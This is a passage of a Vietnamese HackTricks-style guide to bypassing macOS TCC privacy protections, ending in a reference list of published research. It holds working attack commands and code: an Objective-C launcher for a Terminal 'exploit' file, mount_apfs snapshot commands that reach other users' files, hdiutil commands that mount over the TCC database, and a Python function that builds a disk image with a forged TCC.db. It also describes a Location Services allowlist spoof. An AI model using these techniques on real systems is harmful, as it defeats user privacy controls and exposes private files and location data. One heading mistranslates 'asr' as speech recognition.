    <key>RunCommandAsShell</key>
    <false/>
    <key>name</key>
    <string>exploit</string>
    <key>type</key>
    <string>Window Settings</string>
</dict>
</plist>
```

Một ứng dụng có thể ghi tập lệnh Terminal vào một vị trí như /tmp rồi khởi chạy tập lệnh đó bằng một lệnh như sau:

```objectivec
// Write plist in /tmp/tcc.terminal
[...]
NSTask *task = [[NSTask alloc] init];
NSString * exploit_location = @"/tmp/tcc.terminal";
task.launchPath = @"/usr/bin/open";
task.arguments = @[@"-a", @"/System/Applications/Utilities/Terminal.app",
exploit_location]; task.standardOutput = pipe;
[task launch];
```

## <span class="translation-source-anchor" id="by-mounting"></span>Thông qua việc gắn kết

### <span class="translation-source-anchor" id="cve-2020-9771---mount_apfs-tcc-bypass-and-privilege-escalation"></span>CVE-2020-9771 - Vượt qua TCC và nâng quyền bằng mount_apfs

**Bất kỳ người dùng nào** (kể cả người dùng không có đặc quyền) cũng có thể tạo và gắn kết ảnh chụp nhanh Time Machine, rồi **truy cập TẤT CẢ các tệp** trong ảnh chụp nhanh đó.\
**Đặc quyền duy nhất** cần thiết là ứng dụng được sử dụng (chẳng hạn như `Terminal`) phải có quyền **Truy cập toàn bộ ổ đĩa** (FDA) (`kTCCServiceSystemPolicyAllfiles`), và quyền này phải do quản trị viên cấp.<sup>[[2]](#references)</sup>

```bash
# Create snapshot
tmutil localsnapshot

# List snapshots
tmutil listlocalsnapshots /
Snapshots for disk /:
com.apple.TimeMachine.2023-05-29-001751.local

# Generate folder to mount it
cd /tmp # I didn it from this folder
mkdir /tmp/snap

# Mount it, "noowners" will mount the folder so the current user can access everything
/sbin/mount_apfs -o noowners -s com.apple.TimeMachine.2023-05-29-001751.local /System/Volumes/Data /tmp/snap

# Access it
ls /tmp/snap/Users/admin_user # This will work
```

Có thể xem phần giải thích chi tiết hơn trong [**báo cáo gốc**](https://theevilbit.github.io/posts/cve_2020_9771/).<sup>[[20]](#references)</sup>

### <span class="translation-source-anchor" id="cve-2021-1784--cve-2021-30808---mount-over-tcc-file"></span>CVE-2021-1784 & CVE-2021-30808 - Gắn đè lên tệp TCC

Ngay cả khi tệp cơ sở dữ liệu TCC được bảo vệ, vẫn có thể **gắn đè thư mục** bằng một tệp TCC.db mới:

```bash
# CVE-2021-1784
## Mount over Library/Application\ Support/com.apple.TCC
hdiutil attach -owners off -mountpoint Library/Application\ Support/com.apple.TCC test.dmg

# CVE-2021-1784
## Mount over ~/Library
hdiutil attach -readonly -owners off -mountpoint ~/Library /tmp/tmp.dmg
```

```python
# This was the python function to create the dmg
def create_dmg():
    os.system("hdiutil create /tmp/tmp.dmg -size 2m -ov -volname \"tccbypass\" -fs APFS 1>/dev/null")
    os.system("mkdir /tmp/mnt")
    os.system("hdiutil attach -owners off -mountpoint /tmp/mnt /tmp/tmp.dmg 1>/dev/null")
    os.system("mkdir -p /tmp/mnt/Application\ Support/com.apple.TCC/")
    os.system("cp /tmp/TCC.db /tmp/mnt/Application\ Support/com.apple.TCC/TCC.db")
    os.system("hdiutil detach /tmp/mnt 1>/dev/null")
```

Xem **mã khai thác đầy đủ** trong [**bài phân tích gốc**](https://theevilbit.github.io/posts/cve-2021-30808/).<sup>[[21]](#references)</sup>

### CVE-2024-40855

Như đã giải thích trong [bài phân tích gốc](https://www.kandji.io/blog/macos-audit-story-part2), CVE này khai thác `diskarbitrationd`.<sup>[[16]](#references)</sup>

Hàm `DADiskMountWithArgumentsCommon` trong framework công khai `DiskArbitration` thực hiện các bước kiểm tra bảo mật. Tuy nhiên, có thể bỏ qua bước này bằng cách gọi trực tiếp `diskarbitrationd`, từ đó sử dụng các thành phần `../` trong đường dẫn và các liên kết tượng trưng.

Điều này cho phép kẻ tấn công gắn kết tùy ý tại bất kỳ vị trí nào, kể cả gắn đè lên cơ sở dữ liệu TCC, nhờ quyền `com.apple.private.security.storage-exempt.heritable` của `diskarbitrationd`.

### <span class="translation-source-anchor" id="asr"></span>nhận dạng giọng nói tự động

Công cụ **`/usr/sbin/asr`** cho phép sao chép toàn bộ ổ đĩa và gắn kết bản sao ở một vị trí khác, qua đó bỏ qua các biện pháp bảo vệ của TCC.

### <span class="translation-source-anchor" id="cve-2022-22655---location-services"></span>CVE-2022-22655 - Dịch vụ định vị

Dịch vụ định vị **không** được lưu trong cơ sở dữ liệu TCC như các dịch vụ khác. Chúng được quản lý bởi `locationd`, tiến trình duy trì danh sách cho phép riêng trong **`/var/db/locationd/clients.plist`**:<sup>[[4]](#references)</sup>

```bash
# Requires FDA to read
sudo plutil -p /var/db/locationd/clients.plist | head -40
```

Mỗi mục được khóa theo ứng dụng khách (ID gói hoặc đường dẫn tệp thực thi) và chứa các trường như `Authorized`, `BundleId`, `Executable` và `Registered`.<sup>[[4]](#references)</sup>

Bản thân tệp `clients.plist` được Sandbox/TCC bảo vệ và không thể chỉnh sửa ngay cả khi là root — nhưng **thư mục `/var/db/locationd/` lại không được bảo vệ khỏi việc gắn kết**. Vì vậy, kẻ tấn công chạy với quyền root có thể tạo ảnh đĩa chứa tệp `clients.plist` của riêng mình (đánh dấu tệp thực thi của chúng là `Authorized`), gắn ảnh đĩa lên thư mục đó rồi khởi động lại `locationd` để danh sách cho phép giả mạo có hiệu lực.<sup>[[3]](#references)</sup>

> [!TIP]
> Đây cũng là kiểu khai thác như các cách vượt qua TCC bằng `hdiutil`/`mount` ở trên: *tệp* được bảo vệ, còn *thư mục chứa tệp đó* thì không, vì vậy bạn thay thế toàn bộ thư mục thay vì tệp.

## <span class="translation-source-anchor" id="by-startup-apps"></span>Thông qua các ứng dụng khởi động


{{#ref}}
../../../../macos-auto-start-locations.md
{{#endref}}

## <span class="translation-source-anchor" id="by-grep"></span>Thông qua grep

Trong một số trường hợp, các tệp lưu trữ thông tin nhạy cảm như email, số điện thoại, tin nhắn... ở những vị trí không được bảo vệ (điều này được xem là lỗ hổng trong Apple).

<figure><img src="../../../../../images/image (474).png" alt=""><figcaption></figcaption></figure>

## <span class="translation-source-anchor" id="synthetic-clicks"></span>Nhấp chuột giả lập

Cách này hiện không còn hiệu quả, nhưng [**trước đây đã từng hiệu quả**](https://twitter.com/noarfromspace/status/639125916233416704/photo/1)**:**

<figure><img src="../../../../../images/image (29).png" alt=""><figcaption></figcaption></figure>

Một cách khác sử dụng [**sự kiện CoreGraphics**](https://objectivebythesea.org/v2/talks/OBTS_v2_Wardle.pdf):<sup>[[17]](#references)</sup>

<figure><img src="../../../../../images/image (30).png" alt="" width="563"><figcaption></figcaption></figure>



## <span class="translation-source-anchor" id="references"></span>Tài liệu tham khảo

- [1] [CVE-2020–9934: Vượt qua khung Transparency, Consent, and Control (TCC) của macOS](https://medium.com/@mattshockl/cve-2020-9934-bypassing-the-os-x-transparency-consent-and-control-tcc-framework-for-4e14806f1de8)
- [2] [Vô tình và cố ý vượt qua các biện pháp bảo vệ quyền riêng tư người dùng của TCC trên macOS](https://www.sentinelone.com/labs/bypassing-macos-tcc-user-privacy-protections-by-accident-and-design/)
- [3] [CVE-2022-22655 - Vượt qua TCC Location Services (báo cáo ban đầu)](https://theevilbit.github.io/posts/cve-2022-22655/)
- [4] [Carmen Sandiego đang ở đâu trên thế giới: Lạm dụng Dịch vụ định vị trên macOS](https://slyd0g.medium.com/where-in-the-world-is-carmen-sandiego-abusing-location-services-on-macos-10e9f4eefb71)
- [5] [Jamf Threat Labs - CVE-2024-44131: Vượt qua TCC, đánh cắp dữ liệu từ iCloud](https://www.jamf.com/blog/tcc-bypass-steals-data-from-icloud/)
- [6] [SQLite - `test_sqllog.c` (các biến môi trường SQLITE_ENABLE_SQLLOG)](https://github.com/sqlite/sqlite/blob/master/src/test_sqllog.c)
- [7] [Apple - Quyền cho phép các biến môi trường DYLD](https://developer.apple.com/documentation/bundleresources/entitlements/com.apple.security.cs.allow-dyld-environment-variables)
- [8] [The Eclectic Light Company - Công chứng: môi trường chạy được gia cố](https://eclecticlight.co/2021/01/07/notarization-the-hardened-runtime/)
- [9] [Phát hiện lỗ hổng zero-day vượt qua TCC trong phần mềm độc hại XCSSET](https://www.jamf.com/blog/zero-day-tcc-bypass-discovered-in-xcsset-malware/)
- [10] [OBTS v5.0: "Điều gì xảy ra trên máy Mac của bạn sẽ ở lại trên iCloud của Apple?!" - Wojciech Regula](https://www.youtube.com/watch?v=_6e2LhmxVc0)
- [11] [Lỗ hổng macOS mới "powerdir" có thể dẫn đến việc truy cập trái phép dữ liệu người dùng](https://www.microsoft.com/en-us/security/blog/2022/01/10/new-macos-vulnerability-powerdir-could-lead-to-unauthorized-user-data-access/)
- [12] [Thay đổi thư mục chính và vượt qua TCC, hay CVE-2020-27937](https://wojciechregula.blog/post/change-home-directory-and-bypass-tcc-aka-cve-2020-27937/)
- [13] [Phát nhạc và vượt qua TCC, còn gọi là CVE-2020-29621](https://wojciechregula.blog/post/play-the-music-and-bypass-tcc-aka-cve-2020-29621/)
- [14] [Cách cướp một chú cáo (Fire)fox](https://wojciechregula.blog/post/how-to-rob-a-firefox/)
- [15] [CVE-2023-26818 - Vượt qua TCC bằng Telegram trên macOS](https://danrevah.github.io/2023/05/15/CVE-2023-26818-Bypass-TCC-with-Telegram/)
- [16] [Kandji - Khám phá các lỗ hổng của Apple: Kiểm tra diskarbitrationd và storagekitd, Phần 2](https://www.kandji.io/blog/macos-audit-story-part2)
- [17] [Patrick Wardle - Objective by the Sea v2.0: Cú nhấp chuột giả lập và các điểm móc sự kiện CoreGraphics](https://objectivebythesea.org/v2/talks/OBTS_v2_Wardle.pdf)
- [18] [breakpointHQ/TCC-ClickJacking - Bằng chứng khái niệm](https://github.com/breakpointHQ/TCC-ClickJacking)
- [19] [Stack Overflow - Thiết lập biến môi trường trên OS X](https://stackoverflow.com/questions/135688/setting-environment-variables-on-os-x/3756686#3756686)
- [20] [theevilbit - CVE-2020-9771: Vượt qua TCC và leo thang đặc quyền bằng mount_apfs](https://theevilbit.github.io/posts/cve_2020_9771/)
- [21] [theevilbit - CVE-2021-30808: Vượt qua TCC bằng cách gắn đè lên cơ sở dữ liệu TCC](https://theevilbit.github.io/posts/cve-2021-30808/)
- [22] [Hơn 20 cách vượt qua các cơ chế bảo mật quyền riêng tư của macOS](https://www.youtube.com/watch?v=W9GxnP8c8FU)
- [23] [Chiến thắng áp đảo trước TCC - Hơn 20 cách MỚI để vượt qua các cơ chế bảo mật quyền riêng tư của macOS](https://www.youtube.com/watch?v=a9hsxPdRxsY)
- [24] [Từ Spotlight đến Apple Intelligence — Lợi dụng lỗ hổng zero-day để đánh cắp dữ liệu thúc đẩy AI trên macOS](https://objective-see.org/blog/blog_0x81.html)
{{#include ../../../../../banners/hacktricks-training.md}}
